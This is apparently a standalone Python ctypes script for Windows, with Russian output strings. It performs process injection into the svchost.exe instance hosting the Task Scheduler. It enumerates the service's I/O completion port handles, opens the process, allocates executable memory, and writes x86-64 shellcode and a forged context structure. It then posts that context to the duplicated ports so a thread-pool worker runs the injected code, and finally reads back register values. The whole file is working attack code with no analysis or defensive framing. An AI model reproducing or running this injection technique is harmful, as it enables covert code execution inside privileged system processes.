import ctypes
import ctypes.wintypes as wt
import os
import struct
import subprocess
import sys
import time

k32 = ctypes.WinDLL("kernel32", use_last_error=True)
ntdll = ctypes.WinDLL("ntdll")


class UNICODE_STRING(ctypes.Structure):
    _fields_ = [("Length", wt.USHORT), ("MaximumLength", wt.USHORT), ("Buffer", wt.LPWSTR)]


class OBJECT_ATTRIBUTES(ctypes.Structure):
    _fields_ = [("Length", wt.ULONG), ("RootDirectory", wt.HANDLE),
                ("ObjectName", ctypes.POINTER(UNICODE_STRING)), ("Attributes", wt.ULONG),
                ("SecurityDescriptor", ctypes.c_void_p),
                ("SecurityQualityOfService", ctypes.c_void_p)]


class CLIENT_ID(ctypes.Structure):
    _fields_ = [("UniqueProcess", wt.HANDLE), ("UniqueThread", wt.HANDLE)]


k32.VirtualAllocEx.argtypes = [wt.HANDLE, wt.LPVOID, ctypes.c_size_t, wt.DWORD, wt.DWORD]
k32.VirtualAllocEx.restype = wt.LPVOID
k32.WriteProcessMemory.argtypes = [wt.HANDLE, wt.LPVOID, wt.LPCVOID, ctypes.c_size_t,
                                   ctypes.POINTER(ctypes.c_size_t)]
k32.ReadProcessMemory.argtypes = [wt.HANDLE, wt.LPCVOID, wt.LPVOID, ctypes.c_size_t,
                                  ctypes.POINTER(ctypes.c_size_t)]
k32.DuplicateHandle.argtypes = [wt.HANDLE, wt.HANDLE, wt.HANDLE, ctypes.POINTER(wt.HANDLE),
                                wt.DWORD, wt.BOOL, wt.DWORD]
k32.PostQueuedCompletionStatus.argtypes = [wt.HANDLE, wt.DWORD, ctypes.c_size_t, ctypes.c_void_p]


def nt_open(pid, access):
    oa = OBJECT_ATTRIBUTES()
    oa.Length = ctypes.sizeof(OBJECT_ATTRIBUTES)
    cid = CLIENT_ID(wt.HANDLE(pid), None)
    h = wt.HANDLE(0)
    st = ntdll.NtOpenProcess(ctypes.byref(h), wt.DWORD(access),
                             ctypes.byref(oa), ctypes.byref(cid))
    return (h.value if (st == 0 and h.value) else None), st


def system_handles():
    size = 1 << 20
    while True:
        buf = ctypes.create_string_buffer(size)
        ret = wt.ULONG(0)
        st = ntdll.NtQuerySystemInformation(64, buf, size, ctypes.byref(ret))
        if (st & 0xFFFFFFFF) == 0xC0000004:
            size = max(ret.value + 0x10000, size * 2)
            continue
        return (st & 0xFFFFFFFF), buf.raw[:ret.value]


def type_index_of_own_port():
    own = k32.CreateIoCompletionPort(wt.HANDLE(-1), None, 0, 0)
    st, data = system_handles()
    count = struct.unpack_from("<I", data, 0)[0]
    off = 16
    for _ in range(count):
        pid = struct.unpack_from("<Q", data, off + 8)[0]
        h = struct.unpack_from("<Q", data, off + 16)[0]
        typ = struct.unpack_from("<H", data, off + 30)[0]
        if pid == os.getpid() and h == own:
            return typ
        off += 40
    return None


def ports_of(pid, ti):
    st, data = system_handles()
    count = struct.unpack_from("<I", data, 0)[0]
    out = []
    off = 16
    for _ in range(count):
        p = struct.unpack_from("<Q", data, off + 8)[0]
        h = struct.unpack_from("<Q", data, off + 16)[0]
        t = struct.unpack_from("<H", data, off + 30)[0]
        if p == pid and t == ti:
            out.append(h)
        off += 40
    return out


def find_svchost(service):
    out = subprocess.check_output(["tasklist", "/svc", "/fo", "csv", "/nh"],
                                  text=True, encoding="cp866", errors="ignore")
    for line in out.splitlines():
        parts = [p.strip('"') for p in line.split('","')]
        if len(parts) >= 3 and parts[0].lower() == "svchost.exe" and service.lower() in parts[2].lower():
            return int(parts[1])
    return None


pid = find_svchost("Schedule")
if not pid:
    sys.exit(1)

ti = type_index_of_own_port()
ports = ports_of(pid, ti)
print("портов в svchost:", [hex(h) for h in ports])

hproc, st = nt_open(pid, 0x478)
if not hproc:
    sys.exit(1)

code_addr = k32.VirtualAllocEx(hproc, None, 0x1000, 0x3000, 0x40)
mark_addr = k32.VirtualAllocEx(hproc, None, 0x1000, 0x3000, 0x04)
written = ctypes.c_size_t(0)
code = (b"\x48\xb8" + struct.pack("<Q", ctypes.cast(mark_addr, ctypes.c_void_p).value)
        + b"\x48\x89\x08\x48\x89\x50\x08\x4c\x89\x40\x10\xc3")
k32.WriteProcessMemory(hproc, code_addr, code, len(code), ctypes.byref(written))

ctx_addr = ctypes.cast(code_addr, ctypes.c_void_p).value + 0x200
ctx = bytearray(0x48)
struct.pack_into("<Q", ctx, 0x38, ctypes.cast(code_addr, ctypes.c_void_p).value)
buf = (ctypes.c_char * len(ctx)).from_buffer(ctx)
k32.WriteProcessMemory(hproc, ctypes.c_void_p(ctx_addr), buf, len(ctx), ctypes.byref(written))

posted = 0
for h in ports:
    dup = wt.HANDLE(0)
    if k32.DuplicateHandle(hproc, wt.HANDLE(h), k32.GetCurrentProcess(),
                           ctypes.byref(dup), 0, False, 0x0002):
        if k32.PostQueuedCompletionStatus(dup, 0, ctx_addr, None):
            posted += 1

time.sleep(2)
raw = ctypes.create_string_buffer(24)
got = ctypes.c_size_t(0)
k32.ReadProcessMemory(hproc, mark_addr, raw, 24, ctypes.byref(got))
rcx, rdx, r8 = struct.unpack("<QQQ", raw.raw[:24])
print("posted=%d rc=0x%x rdx=0x%x r8=0x%x" % (posted, rcx, rdx, r8))
